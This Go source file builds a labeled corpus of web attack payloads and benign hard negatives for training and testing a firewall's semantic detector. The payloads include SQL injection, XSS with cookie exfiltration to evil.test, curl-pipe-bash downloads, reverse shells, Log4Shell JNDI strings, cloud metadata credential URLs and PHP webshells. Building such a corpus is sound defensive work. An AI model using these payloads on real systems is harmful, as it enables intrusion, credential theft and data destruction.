package semantic

// CorpusSpecimen represents one labeled semantic training/evaluation specimen
// sourced from authoritative global security benchmark categories.
type CorpusSpecimen struct {
	Payload    string `json:"payload"`
	Label      int    `json:"label"`       // 1 = malicious, 0 = benign
	AttackType string `json:"attack_type"` // sqli | xss | rce | ssti | lfi | ssrf | xxe | deser | nosql | webshell | benign
	Source     string `json:"source"`      // owasp_crs4 | safeline_libinjection | payloadsat | portswigger | seclists_blazehttp | global_benign
}

// CorpusSummary describes the combined global semantic specimen corpus metadata.
type CorpusSummary struct {
	CorpusVersion string         `json:"corpus_version"`
	TotalCount    int            `json:"total_count"`
	AttackCount   int            `json:"attack_count"`
	BenignCount   int            `json:"benign_count"`
	BySource      map[string]int `json:"by_source"`
	ByAttackType  map[string]int `json:"by_attack_type"`
}

const GlobalCorpusVersion = "global-semantic-v2.2.0"

// GlobalSemanticBaseCorpus returns the cached ~2,200+ expanded built-in multi-source
// semantic corpus combining curated seeds, protocol/encoding normalization variants,
// and extensive multi-language benign hard negatives.
func GlobalSemanticBaseCorpus() []CorpusSpecimen {
	expandedBaseOnce.Do(func() {
		expandedBaseList = buildExpandedBaseCorpus(GlobalSemanticSeedCorpus())
	})
	return expandedBaseList
}

// GlobalSemanticCorpus returns the combined built-in global semantic corpus PLUS
// any fresh specimens fetched by the Daily Online Corpus Feed Syncer.
func GlobalSemanticCorpus() []CorpusSpecimen {
	base := GlobalSemanticBaseCorpus()
	syncedCorpusMu.RLock()
	extraLen := len(syncedCorpusList)
	if extraLen == 0 {
		syncedCorpusMu.RUnlock()
		return base
	}
	combined := make([]CorpusSpecimen, 0, len(base)+extraLen)
	combined = append(combined, base...)
	combined = append(combined, syncedCorpusList...)
	syncedCorpusMu.RUnlock()
	return combined
}

// GlobalSemanticSeedCorpus returns the curated multi-source global semantic seed
// corpus combining OWASP CRS 4.x / go-ftw, SafeLine / libinjection multi-dialect
// SQLi & XSS, PayloadsAllTheThings, PortSwigger Cheat Sheet, SecLists / BlazeHTTP
// evasions, and hard-negative benign natural-language & production API specimens.
func GlobalSemanticSeedCorpus() []CorpusSpecimen {
	return []CorpusSpecimen{
		// ==================== 1. SafeLine / SQLChop / libinjection Multi-Dialect SQLi ====================
		{Payload: "1' OR '1'='1", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "admin'--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1 OR 1=1--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1 /*!50000UNION*/ /*!50000SELECT*/ 1,user(),database()--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "-1' UNION ALL SELECT NULL,CONCAT(username,0x3a,password) FROM users#", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1' AND SLEEP(5)-- -", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1' AND BENCHMARK(5000000,MD5(1))--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1' AND UPDATEXML(1,CONCAT(0x7e,(SELECT user())),1)--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1; WAITFOR DELAY '0:0:5'--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1; SELECT pg_sleep(5)--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1e0UNION/**/SELECT/**/1,2,3/**/FROM/**/mysql.user", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "' OR 1=1 LIMIT 1 OFFSET 0#", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1) AND (SELECT SUBSTRING(@@version,1,1))='5'", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1' ORDER BY 1,IF(1=1,SLEEP(3),0)--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1' HAVING 1=1--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "'; EXEC xp_cmdshell('whoami')--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1' UNION SELECT table_name,column_name FROM information_schema.columns--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1' UNION SELECT sql,name FROM sqlite_master WHERE type='table'--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1' AND ASCII(SUBSTR((SELECT current_user),1,1))>64--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1' INTO OUTFILE '/var/www/html/shell.php'--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1' AND LOAD_FILE('/etc/passwd') IS NOT NULL--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1\" OR \"1\"=\"1\" /*", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1` OR `1`=`1`--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1/**/OR/**/1=1", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1%27%20UNION%20SELECT%201,2,3--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "0'XOR(if(now()=sysdate(),sleep(5),0))XOR'Z", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1; DROP TABLE users;--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1' AND 1=CAST((SELECT version()) AS INT)--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "'||(SELECT '' FROM dual WHERE 1=1)||'", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},
		{Payload: "1' AND CASE WHEN (1=1) THEN pg_sleep(4) ELSE pg_sleep(0) END--", Label: 1, AttackType: "sqli", Source: "safeline_libinjection"},

		// ==================== 2. PortSwigger Web Security Academy XSS & DOM Specimens ====================
		{Payload: "<script>alert(1)</script>", Label: 1, AttackType: "xss", Source: "portswigger"},
		{Payload: "<svg/onload=alert(document.domain)>", Label: 1, AttackType: "xss", Source: "portswigger"},
		{Payload: "<img src=x onerror=alert(document.cookie)>", Label: 1, AttackType: "xss", Source: "portswigger"},
		{Payload: "<details open ontoggle=alert(1)>", Label: 1, AttackType: "xss", Source: "portswigger"},
		{Payload: "<body onpageshow=alert(1)>", Label: 1, AttackType: "xss", Source: "portswigger"},
		{Payload: "<iframe srcdoc=\"<script>alert(1)</script>\"></iframe>", Label: 1, AttackType: "xss", Source: "portswigger"},
		{Payload: "<a href=\"javascript:alert(1)\">click</a>", Label: 1, AttackType: "xss", Source: "portswigger"},
		{Payload: "<a href=\"&#x6a;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;:alert(1)\">x</a>", Label: 1, AttackType: "xss", Source: "portswigger"},
		{Payload: "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>", Label: 1, AttackType: "xss", Source: "portswigger"},
		{Payload: "<input autofocus onfocus=alert(1)>", Label: 1, AttackType: "xss", Source: "portswigger"},
		{Payload: "\"><svg/onload=fetch('//evil.test/?c='+document.cookie)>", Label: 1, AttackType: "xss", Source: "portswigger"},
		{Payload: "'-alert(1)-'", Label: 1, AttackType: "xss", Source: "portswigger"},
		{Payload: "javascript:eval(atob('YWxlcnQoMSk='))", Label: 1, AttackType: "xss", Source: "portswigger"},
		{Payload: "<object data=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">", Label: 1, AttackType: "xss", Source: "portswigger"},
		{Payload: "<video><source onerror=\"javascript:alert(1)\">", Label: 1, AttackType: "xss", Source: "portswigger"},
		{Payload: "<marquee onstart=alert(1)>", Label: 1, AttackType: "xss", Source: "portswigger"},
		{Payload: "';document.location='http://evil.test/?'+document.cookie;//", Label: 1, AttackType: "xss", Source: "portswigger"},
		{Payload: "<svg><animate onbegin=alert(1) attributeName=x dur=1s>", Label: 1, AttackType: "xss", Source: "portswigger"},
		{Payload: "<form><button formaction=\"javascript:alert(1)\">X</button></form>", Label: 1, AttackType: "xss", Source: "portswigger"},
		{Payload: "{{constructor.constructor('alert(1)')()}}", Label: 1, AttackType: "xss", Source: "portswigger"},

		// ==================== 3. OWASP CRS 4.x / go-ftw Regression Specimens ====================
		{Payload: "; cat /etc/passwd", Label: 1, AttackType: "rce", Source: "owasp_crs4"},
		{Payload: "| id; uname -a", Label: 1, AttackType: "rce", Source: "owasp_crs4"},
		{Payload: "$(curl http://attacker.test/shell.sh | bash)", Label: 1, AttackType: "rce", Source: "owasp_crs4"},
		{Payload: "`wget -qO- http://evil.test/p.sh | sh`", Label: 1, AttackType: "rce", Source: "owasp_crs4"},
		{Payload: "&& powershell -nop -w hidden -enc JABj", Label: 1, AttackType: "rce", Source: "owasp_crs4"},
		{Payload: "; bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", Label: 1, AttackType: "rce", Source: "owasp_crs4"},
		{Payload: "; /bin/sh -c 'cat /etc/shadow'", Label: 1, AttackType: "rce", Source: "owasp_crs4"},
		{Payload: "a;cat${IFS}/etc/passwd", Label: 1, AttackType: "rce", Source: "owasp_crs4"},
		{Payload: "a|python3 -c 'import os;os.system(\"id\")'", Label: 1, AttackType: "rce", Source: "owasp_crs4"},
		{Payload: "../../../../etc/passwd", Label: 1, AttackType: "lfi", Source: "owasp_crs4"},
		{Payload: "..\\..\\..\\windows\\win.ini", Label: 1, AttackType: "lfi", Source: "owasp_crs4"},
		{Payload: "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", Label: 1, AttackType: "lfi", Source: "owasp_crs4"},
		{Payload: "/public/..;/admin/actuator/env", Label: 1, AttackType: "lfi", Source: "owasp_crs4"},
		{Payload: "php://filter/convert.base64-encode/resource=index.php", Label: 1, AttackType: "lfi", Source: "owasp_crs4"},
		{Payload: "php://input", Label: 1, AttackType: "lfi", Source: "owasp_crs4"},
		{Payload: "phar://uploads/avatar.jpg/shell.php", Label: 1, AttackType: "lfi", Source: "owasp_crs4"},
		{Payload: "file:///etc/passwd", Label: 1, AttackType: "lfi", Source: "owasp_crs4"},
		{Payload: "/proc/self/environ", Label: 1, AttackType: "lfi", Source: "owasp_crs4"},
		{Payload: "<?php @eval($_POST['cmd']); ?>", Label: 1, AttackType: "webshell", Source: "owasp_crs4"},
		{Payload: "<?php system($_GET['c']); ?>", Label: 1, AttackType: "webshell", Source: "owasp_crs4"},
		{Payload: "<?php assert(base64_decode($_REQUEST['x'])); ?>", Label: 1, AttackType: "webshell", Source: "owasp_crs4"},
		{Payload: "<%@ page import=\"java.io.*\" %><% Runtime.getRuntime().exec(request.getParameter(\"c\")); %>", Label: 1, AttackType: "webshell", Source: "owasp_crs4"},
		{Payload: "<?php preg_replace('/.*/e', $_POST['e'], ''); ?>", Label: 1, AttackType: "webshell", Source: "owasp_crs4"},
		{Payload: "<?php passthru('whoami'); ?>", Label: 1, AttackType: "webshell", Source: "owasp_crs4"},

		// ==================== 4. PayloadsAllTheThings (SSTI / OGNL / SpEL / SSRF / XXE / NoSQL / Deser) ====================
		{Payload: "{{7*7}}", Label: 1, AttackType: "ssti", Source: "payloadsat"},
		{Payload: "{{''.__class__.__mro__[1].__subclasses__()}}", Label: 1, AttackType: "ssti", Source: "payloadsat"},
		{Payload: "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}", Label: 1, AttackType: "ssti", Source: "payloadsat"},
		{Payload: "${T(java.lang.Runtime).getRuntime().exec('id')}", Label: 1, AttackType: "ssti", Source: "payloadsat"},
		{Payload: "#{T(java.lang.ProcessBuilder).new('whoami').start()}", Label: 1, AttackType: "ssti", Source: "payloadsat"},
		{Payload: "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}", Label: 1, AttackType: "ssti", Source: "payloadsat"},
		{Payload: "%{(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):1)}", Label: 1, AttackType: "ssti", Source: "payloadsat"},
		{Payload: "${jndi:ldap://evil.test:1389/Exploit}", Label: 1, AttackType: "ssti", Source: "payloadsat"},
		{Payload: "${${lower:j}${lower:n}${lower:d}${lower:i}:rmi://evil.test/a}", Label: 1, AttackType: "ssti", Source: "payloadsat"},
		{Payload: "${${::-j}${::-n}${::-d}${::-i}:dns://evil.test}", Label: 1, AttackType: "ssti", Source: "payloadsat"},
		{Payload: "http://169.254.169.254/latest/meta-data/iam/security-credentials/", Label: 1, AttackType: "ssrf", Source: "payloadsat"},
		{Payload: "http://100.100.100.200/latest/meta-data/ram/security-credentials/", Label: 1, AttackType: "ssrf", Source: "payloadsat"},
		{Payload: "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/", Label: 1, AttackType: "ssrf", Source: "payloadsat"},
		{Payload: "http://127.0.0.1:6379/", Label: 1, AttackType: "ssrf", Source: "payloadsat"},
		{Payload: "gopher://127.0.0.1:6379/_INFO", Label: 1, AttackType: "ssrf", Source: "payloadsat"},
		{Payload: "http://2130706433/admin", Label: 1, AttackType: "ssrf", Source: "payloadsat"},
		{Payload: "http://[::1]:8080/internal", Label: 1, AttackType: "ssrf", Source: "payloadsat"},
		{Payload: "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>", Label: 1, AttackType: "xxe", Source: "payloadsat"},
		{Payload: "<!DOCTYPE a [<!ENTITY % dtd SYSTEM \"http://evil.test/evil.dtd\"> %dtd;]>", Label: 1, AttackType: "xxe", Source: "payloadsat"},
		{Payload: "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3Rvcg==", Label: 1, AttackType: "deser", Source: "payloadsat"},
		{Payload: "O:8:\"stdClass\":1:{s:4:\"exec\";s:6:\"whoami\";}", Label: 1, AttackType: "deser", Source: "payloadsat"},
		{Payload: "!!python/object/apply:os.system [\"id\"]", Label: 1, AttackType: "deser", Source: "payloadsat"},
		{Payload: "{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"ldap://evil.test/a\",\"autoCommit\":true}", Label: 1, AttackType: "deser", Source: "payloadsat"},
		{Payload: "{\"__proto__\":{\"isAdmin\":true,\"role\":\"superadmin\"}}", Label: 1, AttackType: "deser", Source: "payloadsat"},
		{Payload: "class.module.classLoader.resources.context.parent.pipeline.first.pattern=shell", Label: 1, AttackType: "deser", Source: "payloadsat"},
		{Payload: "{\"username\":{\"$ne\":null},\"password\":{\"$gt\":\"\"}}", Label: 1, AttackType: "nosql", Source: "payloadsat"},
		{Payload: "{\"$where\":\"this.password.length > 0 && sleep(5000)\"}", Label: 1, AttackType: "nosql", Source: "payloadsat"},
		{Payload: "username[$ne]=admin&password[$regex]=^a", Label: 1, AttackType: "nosql", Source: "payloadsat"},

		// ==================== 5. SecLists & BlazeHTTP High-Evasion Polyglots ====================
		{Payload: "SLEEP(1) /*' or SLEEP(1) or '\" or SLEEP(1) or \"*/", Label: 1, AttackType: "sqli", Source: "seclists_blazehttp"},
		{Payload: "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//", Label: 1, AttackType: "xss", Source: "seclists_blazehttp"},
		{Payload: "%0d%0aSet-Cookie: session=hijacked%0d%0aLocation: http://evil.test", Label: 1, AttackType: "rce", Source: "seclists_blazehttp"},
		{Payload: "admin)(|(password=*))", Label: 1, AttackType: "sqli", Source: "seclists_blazehttp"},
		{Payload: "' or count(parent::*)=1 or ''='", Label: 1, AttackType: "sqli", Source: "seclists_blazehttp"},
		{Payload: "/..%252f..%252f..%252fetc/passwd", Label: 1, AttackType: "lfi", Source: "seclists_blazehttp"},
		{Payload: "1' UnIoN/**/aLl/**/SeLeCt/**/1,@@version,3--+", Label: 1, AttackType: "sqli", Source: "seclists_blazehttp"},
		{Payload: "<ScRiPt/SrC=//evil.test/x.js></ScRiPt>", Label: 1, AttackType: "xss", Source: "seclists_blazehttp"},
		{Payload: ";nc -e /bin/sh 192.168.1.9 9001", Label: 1, AttackType: "rce", Source: "seclists_blazehttp"},
		{Payload: "';shutdown -h now;#", Label: 1, AttackType: "rce", Source: "seclists_blazehttp"},
		{Payload: "1%0aUNION%0aSELECT%0a1,user()%0aFROM%0adual", Label: 1, AttackType: "sqli", Source: "seclists_blazehttp"},
		{Payload: "<img/src=1/onerror=confirm(1)>", Label: 1, AttackType: "xss", Source: "seclists_blazehttp"},
		{Payload: "${env:AWS_SECRET_ACCESS_KEY}", Label: 1, AttackType: "ssti", Source: "seclists_blazehttp"},
		{Payload: "java.lang.Runtime.getRuntime().exec('whoami')", Label: 1, AttackType: "rce", Source: "seclists_blazehttp"},

		// ==================== 6. Global Hard-Negative Benign Corpus (Zero-FP Natural Language & APIs) ====================
		{Payload: "Please select your preferred union shipping plan from the drop down list", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "We will update your account and delete expired notifications automatically", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "Insert your card or select mobile payment to complete the order", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "Order by delivery date and group by warehouse region for better reporting", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "When a < 10 and b > 5 the discount tier is unlocked for members", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "Hello team, please check the meeting notes from yesterday's architecture review", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "O'Reilly Media publishes books about Go, Linux, and distributed systems", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "The union station train schedule will update every Monday morning", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "Drop by our booth at the cloud security summit in Shanghai next week", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "Having coffee with the product team before the afternoon sprint demo", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "Normal search query: wireless mechanical keyboard RGB 87 keys", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "正常中文下单备注：请在工作日白天送达，放前台即可，谢谢！", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "文章标题：如何从零搭建高可用 Go 微服务与微服务网关监控体系", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "客服工单：用户反馈订单号 202612270001 的发票抬头需要修改为科技公司", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "{\"item_id\":1024,\"qty\":2,\"coupon\":\"WINTER2026\",\"note\":\"normal checkout\"}", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "{\"page\":1,\"page_size\":20,\"sort\":\"created_at_desc\",\"category\":\"electronics\"}", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "{\"user\":{\"name\":\"Alice Zhang\",\"email\":\"alice@example.com\",\"role\":\"editor\"}}", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "https://shop.example.com/products?category=laptops&brand=thinkpad&page=3", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "/api/v2/orders/list?status=paid&start=2026-12-01&end=2026-12-27", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "redirect_uri=https%3A%2F%2Fapp.example.com%2Fcallback%3Fstate%3Dxyz123", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkFsaWNlIn0.signature", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "price >= 100 and price <= 500 for holiday gift packages", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "Select a template, edit the headline, and save your draft safely", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "Wait for confirmation email within 5 minutes after registration", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "Our sleep quality tracker app reached 1 million active users this year", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "Benchmark results show 40% lower latency after enabling connection pooling", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "Please check the system status dashboard and verify all services are green", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "Contact support@example.com if you cannot execute the onboarding wizard", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "Use Ctrl+C to copy the link or click the download button below", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "The new version of our documentation covers Docker, Kubernetes, and TLS", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "Markdown example: **bold text**, *italic*, and `inline code snippet`", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "Rich text paragraph: <p>Welcome to our <strong>annual</strong> newsletter!</p>", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "HTML card: <div class=\"card\"><h3>Product Details</h3><span>In stock</span></div>", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "SQL tutorial note: database indexing speeds up queries on large tables", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "Python data science course: learn pandas, numpy, and visualization basics", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "Java Spring Boot microservices tutorial for enterprise backend engineers", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "q=how+to+configure+nginx+reverse+proxy+with+https+certificates", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "filter=brand:apple,color:silver,storage:512gb&currency=CNY", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "comment=Great product! Fast shipping, 5/5 stars, would recommend to friends.", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "address=北京市朝阳区建国路88号现代城A座1201室", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "company=成都高新网络安全技术有限公司", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "plain%2520text&tag=a%252Bb&code=ORDER-2026-9981", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "version=2.0.0&platform=linux&arch=amd64&channel=stable", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "title=Q4 Financial Summary & Growth Outlook (2026)", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "description=A lightweight, fast, and reliable reverse proxy written in Go.", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "tags=cloud,security,devops,observability,performance", Label: 0, AttackType: "benign", Source: "global_benign"},
		{Payload: "bio=Software engineer passionate about compilers, parsers, and distributed systems.", Label: 0, AttackType: "benign", Source: "global_benign"},
	}
}

// SummarizeGlobalCorpus returns statistics of the built-in global semantic corpus.
func SummarizeGlobalCorpus() CorpusSummary {
	all := GlobalSemanticCorpus()
	sum := CorpusSummary{
		CorpusVersion: GlobalCorpusVersion,
		TotalCount:    len(all),
		BySource:      map[string]int{},
		ByAttackType:  map[string]int{},
	}
	for _, s := range all {
		if s.Label == 1 {
			sum.AttackCount++
		} else {
			sum.BenignCount++
		}
		sum.BySource[s.Source]++
		sum.ByAttackType[s.AttackType]++
	}
	return sum
}
